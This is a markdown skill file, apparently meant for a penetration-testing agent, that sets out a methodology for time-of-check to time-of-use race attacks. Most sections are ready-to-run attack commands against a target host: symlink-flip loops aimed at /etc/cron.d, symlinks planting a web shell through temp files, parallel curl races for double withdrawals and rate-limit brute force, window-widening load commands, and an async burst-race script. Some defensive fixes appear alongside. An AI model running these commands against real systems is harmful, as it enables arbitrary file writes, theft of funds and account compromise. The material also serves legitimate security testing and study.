---
name: toctou-attacks
aliases: ["toctou-attacks"]
category: vulnerabilities
description: Time-of-check to time-of-use (TOCTOU) attack methodology — file system race conditions, database TOCTOU, API race windows, symlink races, and atomic operation bypass across filesystems, databases, and distributed systems
depends_on: [race-conditions, business-logic]
---

# TOCTOU — Time-of-Check to Time-of-Use Attacks

TOCTOU is the vulnerability class where a condition is validated (the check) and then the validated resource is used (the use) — but something changes between those two events. The gap is always there; the question is whether an attacker can fit through it. These bugs exist at every layer of the stack: filesystem, database, API, blockchain, and distributed systems.

## The TOCTOU Model

```
TIME ──────────────────────────────────────────────►

    [CHECK]                    [USE]
    if file is safe:           open(file, 'w')
        proceed
              ▲
              │  ATTACK WINDOW
              │  (nanoseconds to seconds depending on the system)
              │
    Attacker replaces file with symlink to /etc/passwd
```

Every TOCTOU has three components:
1. **The Guard**: What condition is checked? (file exists, balance sufficient, token valid, rate limit not exceeded)
2. **The Window**: How long between check and use? (CPU instruction, database transaction, network round-trip, user interaction)
3. **The Swap**: What can the attacker change in that window? (symlink, database row, request parameter, blockchain state)

## Phase 1: TOCTOU Surface Discovery

### Identify Check-Use Pairs

Search the codebase for patterns where a value is checked and then the same or related value is used:

```bash
# Filesystem TOCTOU patterns
grep -rn 'os.path.exists\|os.access\|os.stat\|Path.exists\|access(' --include='*.py' .
grep -rn 'File.exists\|file.exists\|Files.exists' --include='*.java' .
grep -rn 'file_exists\|is_file\|is_dir' --include='*.php' .
grep -rn 'fs.existsSync\|fs.access\|fs.stat' --include='*.js' .

# Database TOCTOU patterns — SELECT then UPDATE/INSERT based on result
grep -rn 'SELECT.*FOR UPDATE' --include='*.sql' .  # Locking used? or missing?

# API TOCTOU patterns — check auth/ownership then perform action
grep -rn 'if.*owner\|if.*authorized\|if.*allowed\|if.*valid' --include='*.py' .
```

### Window Size Estimation

The attack window determines exploit feasibility:

| Window Type | Duration | Exploit Strategy |
|------------|----------|-----------------|
| Same CPU instruction | Nanoseconds | Depends on CPU speculative execution |
| Between SQL statements | Microseconds | Connection-level race |
| Between HTTP requests | Milliseconds | Parallel request racing |
| Between transaction and commit | Millis to seconds | Transaction ordering attack |
| Between user actions | Seconds to minutes | Victim-assisted TOCTOU |
| Between block confirmations | Seconds to minutes (blockchain) | Frontrunning |
| Between cron jobs | Minutes to hours | Scheduled job race |

## Phase 2: Filesystem TOCTOU

### Classic Symlink Race

```bash
# Vulnerable pattern (Python):
# if not os.path.exists(path):
#     os.makedirs(path)
# Attacker: creates symlink between check and makedirs

# Test: Race the check and the use
# Terminal 1 (attacker loop):
while true; do
    ln -sf /tmp/safe_dir /tmp/target_dir
    sleep 0.001
    ln -sf /etc/cron.d /tmp/target_dir
    sleep 0.001
done

# Terminal 2 (trigger the vulnerable code repeatedly):
while true; do
    # Invoke the vulnerable file write operation
    curl -X POST https://target.com/upload -F "file=@test.txt;filename=../../tmp/target_dir/payload"
done

# If the symlink flip aligns with the window → file written to /etc/cron.d
```

### Atomic Operation Verification

```bash
# Check if the code uses atomic operations:
# SAFE: os.rename() — atomic on same filesystem
# SAFE: os.makedirs(path, exist_ok=True) — atomic check+create
# UNSAFE: if not exists(path): os.makedirs(path) — two operations, window in between

# Test: Does the app use open() with O_CREAT | O_EXCL?
# These flags make file creation atomic — no TOCTOU window
grep -rn 'O_CREAT\|O_EXCL\|os.open\|open(.*x' --include='*.py' .
```

### Tmpfile / Temp Directory TOCTOU

```bash
# Vulnerable pattern: predictable temp file name
# /tmp/app_upload_12345.txt → attacker creates symlink before app writes

# Test: Predict temp file names
# If files are named /tmp/app_<timestamp>.txt → predictable
# If files are named /tmp/app_<pid>_<increment>.txt → semi-predictable (PID range is small)

# Predict PID-based naming:
# PIDs on Linux are 1-4194304, but for a running service they're typically in a small range
# Create symlinks for the PID range of the target process
for pid in $(seq $(pgrep -o app) $(pgrep -n app)); do
    ln -sf /var/www/html/shell.php /tmp/app_${pid}_0.txt
done
```

### Temporary File Cleanup Races

```bash
# Deletion then re-creation = classic TOCTOU
# 1. App checks if old temp file exists, deletes it
# 2. App creates new temp file with same name
# 3. Attacker creates symlink between delete and create

# Check for cleanup-then-create patterns:
grep -rn 'os.remove\|os.unlink\|unlink(' --include='*.py' .
# Look for: remove temp file → create temp file with same name
```

## Phase 3: Database TOCTOU

### SELECT-then-UPDATE Race

```sql
-- Vulnerable: check balance, then update
-- Transaction 1: SELECT balance FROM accounts WHERE id=1;  → 100
-- Transaction 2: SELECT balance FROM accounts WHERE id=1;  → 100 (same)
-- Transaction 1: UPDATE accounts SET balance=0 WHERE id=1;  → OK
-- Transaction 2: UPDATE accounts SET balance=0 WHERE id=1;  → OK (should fail!)
-- Both transactions withdrew from 100 → double spend

-- Safe: atomic check+update with row lock
-- UPDATE accounts SET balance = balance - 50 WHERE id=1 AND balance >= 50;
-- If balance < 50 → 0 rows affected → abort
```

```bash
# Test: Parallel requests that check then use
# Race 10 parallel withdrawal requests
for i in $(seq 1 10); do
    curl -X POST https://target.com/api/withdraw \
        -H 'Content-Type: application/json' \
        -d '{"amount": 100}' \
        -H 'X-Request-ID: race_'"$i" &
done
wait
# Check final balance — is it negative? Did more than account balance get withdrawn?
```

### Increment Race

```sql
-- Vulnerable: read-increment-write
-- current = SELECT value FROM counters WHERE name='tickets';
-- UPDATE counters SET value = current + 1 WHERE name='tickets';
-- Two concurrent requests both read 5, both write 6 → lost update

-- Safe: atomic increment
-- UPDATE counters SET value = value + 1 WHERE name='tickets';
```

```bash
# Test: Race 100 parallel increments
for i in $(seq 1 100); do
    curl -X POST https://target.com/api/counter/increment &
done
wait
curl https://target.com/api/counter
# Expected: 100. Actual: 100? Or less (lost updates)?
```

### Unique Constraint Race

```sql
-- Vulnerable: check-then-insert for uniqueness
-- if not exists(SELECT 1 FROM users WHERE email='x@y.com'):
--     INSERT INTO users(email) VALUES('x@y.com')
-- Two concurrent requests both pass the check → both insert → duplicate

-- Safe: UNIQUE constraint on email column + handle the duplicate error
```

```bash
# Test: Parallel registration with same email
for i in $(seq 1 5); do
    curl -X POST https://target.com/api/register \
        -H 'Content-Type: application/json' \
        -d '{"email": "same@email.com", "password": "test123"}' &
done
wait
# Check: did more than one succeed? Are there duplicate users?
```

## Phase 4: API TOCTOU

### Authorization TOCTOU

```bash
# Vulnerable pattern:
# 1. Check: is user authorized to access resource X?
# 2. Use: perform action on resource X
# Attacker: change resource X between check and use

# Test: Resource swap between auth check and action
# Step 1: Create two resources, one owned by attacker, one by victim
curl -c cookies.txt -X POST https://target.com/api/documents \
    -H 'Content-Type: application/json' \
    -d '{"title": "attacker_doc", "content": "test"}'
# Response: {"id": 100, "title": "attacker_doc"}

# Step 2: Race the endpoint that checks ownership then performs action
# Send parallel requests: one with attacker's doc ID, one to change ownership
curl -b cookies.txt -X POST https://target.com/api/documents/100/delete &
curl -b cookies.txt -X PUT https://target.com/api/documents/100/share \
    -d '{"user_id": 456, "role": "owner"}' &
wait
# If delete passes auth check before share changes owner → deleted victim's doc
```

### Rate Limit TOCTOU

```bash
# Vulnerable: check rate limit counter, then increment it
# Attacker: race N requests before the counter increments

# Test: Burst race against rate limiter
# Send 100 parallel requests — do they all pass the rate limit check
# before any of them increment the counter?
for i in $(seq 1 100); do
    curl -s -X POST https://target.com/api/login \
        -d "user=test&pass=guess_$i" &
done
wait
# If 100 pass instead of 5 → rate limiter has a TOCTOU window
```

### Token Verification TOCTOU

```bash
# Vulnerable: validate token, then use it
# Attacker: race token validation with token revocation

# Test: Use a token that gets revoked between validation and use
curl -c cookies.txt -X POST https://target.com/api/login \
    -d 'user=victim&pass=correct'
# Get reset token
curl -b cookies.txt -X POST https://target.com/api/reset/request \
    -d 'email=victim@target.com'
# Race: use token and revoke it simultaneously
curl -X POST https://target.com/api/reset/confirm \
    -d 'token=TOKEN1&password=newpass' &
curl -X POST https://target.com/api/reset/confirm \
    -d 'token=TOKEN1&password=newpass2' &
wait
# If both succeed → token not invalidated atomically
```

## Phase 5: Distributed System TOCTOU

### Blockchain TOCTOU (Frontrunning)

```
Block N:   Attacker sees pending victim transaction in mempool
           Victim TX: swap(100 ETH for DAI at price P)
Block N+1: Attacker submits higher-gas TX before victim
           Attacker TX: swap(1000 ETH for DAI at price P)  [shifts price]
Block N+2: Victim TX executes at worse price
           Attacker TX: swap(DAI back to ETH at new price)  [profit]
```

```bash
# Test: Does the protocol have frontrunning protection?
# Check for:
# - Slippage protection (amountOutMin parameter)
# - Commit-reveal schemes
# - Time-weighted average price (TWAP) instead of spot price
# - Transaction ordering dependencies
```

### Message Queue TOCTOU

```
# Vulnerable: check inventory → publish order message → consumer reads inventory
# Consumer: reads inventory at time of consumption, not at time of order
# Attacker: place order, then deplete inventory before consumer processes

# Test: Order during low inventory, deplete before processing
curl -X POST https://target.com/api/orders \
    -d '{"product_id": 42, "quantity": 100}'
# Immediately deplete inventory via another channel
curl -X POST https://target.com/api/admin/inventory/42 \
    -d '{"quantity": 0}'
# Consumer processes the order — does it validate inventory at consumption time?
```

### Cache TOCTOU

```bash
# Vulnerable: cache lookup → compute → store back
# Attacker: evict cache entry between lookup and store

# Test: Cause cache eviction during operation
curl -s 'https://target.com/api/data?key=cached_value'
# Rapidly request many different keys to fill cache and evict target
for i in $(seq 1 10000); do
    curl -s "https://target.com/api/data?key=filler_$i" &
done
# Re-request target key — does it return stale or corrupted data?
```

## Phase 6: TOCTOU Exploitation Engineering

### Window Widening Techniques

```bash
# 1. System load — increase CPU/IO load to widen the window
stress --cpu 8 --io 4 --timeout 60s &
# During high load, OS scheduling quantum increases → bigger TOCTOU window

# 2. Network latency — maximize round-trip time
# If the check is on a remote service, increase latency:
tc qdisc add dev eth0 root netem delay 500ms
# Now the window between remote check and local use is 500ms wider

# 3. Disk I/O saturation — filesystem operations slow under load
dd if=/dev/zero of=/tmp/bigfile bs=1M count=10000 &
# During heavy disk I/O, filesystem TOCTOU windows widen

# 4. Garbage collection — trigger GC pause in the target language
# Java: request large object allocations to trigger Full GC
# Python: trigger reference cycle collection
# Go: trigger stack growth
```

### Race Success Rate Optimization

```bash
# Single-race: try once, probability P
# Multi-race: try N times, probability 1-(1-P)^N

# For a 1ms window and 1000 attempts:
python3 -c "
P_window = 0.001  # 1ms window, 1 attempt per ms
N_attempts = 1000
P_success = 1 - (1 - P_window) ** N_attempts
print(f'Success probability: {P_success:.2%}')  # ~63%
"

# Burst-race: send all requests simultaneously to hit the window
# Use sendmmsg() or async I/O for true parallelism
python3 << 'EOF'
import asyncio, aiohttp
async def race():
    async with aiohttp.ClientSession() as session:
        tasks = [session.post('https://target.com/api/endpoint', json={'val': i})
                 for i in range(100)]
        responses = await asyncio.gather(*tasks)
        return [r.status for r in responses]
asyncio.run(race())
EOF
```

## Testing Methodology

### Phase 1: Surface Analysis
- [ ] Identify all check-then-use patterns (filesystem, database, API, auth, rate limiting)
- [ ] Estimate window size for each pattern
- [ ] Classify by exploitability: wide window (>1ms) vs narrow window (<1ms)

### Phase 2: Filesystem TOCTOU
- [ ] Test symlink races on file creation, deletion, permission changes
- [ ] Test temp file races (predictable names, cleanup races)
- [ ] Check for atomic operations (rename vs open, O_EXCL usage)

### Phase 3: Database TOCTOU
- [ ] Test SELECT-then-UPDATE for race conditions
- [ ] Test increment races (read-increment-write vs atomic UPDATE)
- [ ] Test unique constraint races (check-then-insert)
- [ ] Check transaction isolation levels

### Phase 4: API TOCTOU
- [ ] Test authorization check-action races
- [ ] Test rate limit check-increment races
- [ ] Test token verification-revocation races
- [ ] Test multi-step workflow state races

### Phase 5: Distributed TOCTOU
- [ ] Test blockchain frontrunning susceptibility
- [ ] Test message queue consumption races
- [ ] Test cache lookup-store races
- [ ] Test distributed lock expiry races

## Validation

- **Race won**: Attacker action inserted between check and use
- **Double spend**: Same resource consumed twice
- **Permission bypass**: Action performed on resource after permission changed
- **Stale data used**: Outdated value used after state changed
- **Duplicate created**: Unique constraint bypassed via race

## Impact

- Double-spend of financial assets
- Privilege escalation via authorization race
- Data corruption via lost updates
- Duplicate resource creation bypassing uniqueness checks
- File overwrite via symlink race (arbitrary file write)
- Rate limit bypass enabling brute force

## Pro Tips

1. The gap between `SELECT` and `UPDATE` is the #1 database TOCTOU — always test with parallel connections, not parallel threads (connections bypass connection-level locks)
2. Filesystem TOCTOU on Linux is harder than it used to be (protected_symlinks in kernel 3.6+) — check if the target runs on an older kernel
3. `SELECT ... FOR UPDATE` only works within a transaction — if the check is outside a transaction, the row lock is released immediately
4. Rate limiters that check-then-increment are universally vulnerable — the fix is `INCREMENT → CHECK` (increment first, then check if over limit)
5. Distributed locks (Redis SETNX, ZooKeeper ephemeral nodes) have their own TOCTOU — the lock can expire between check and use
6. The `/tmp` directory is world-writable and the #1 filesystem TOCTOU target — always check temp file creation patterns first
7. Gas price is the blockchain TOCTOU window — higher gas = smaller window between blocks for frontrunning
8. True parallelism requires `sendmmsg()` or async I/O — serial requests (even in threads) don't reliably hit TOCTOU windows
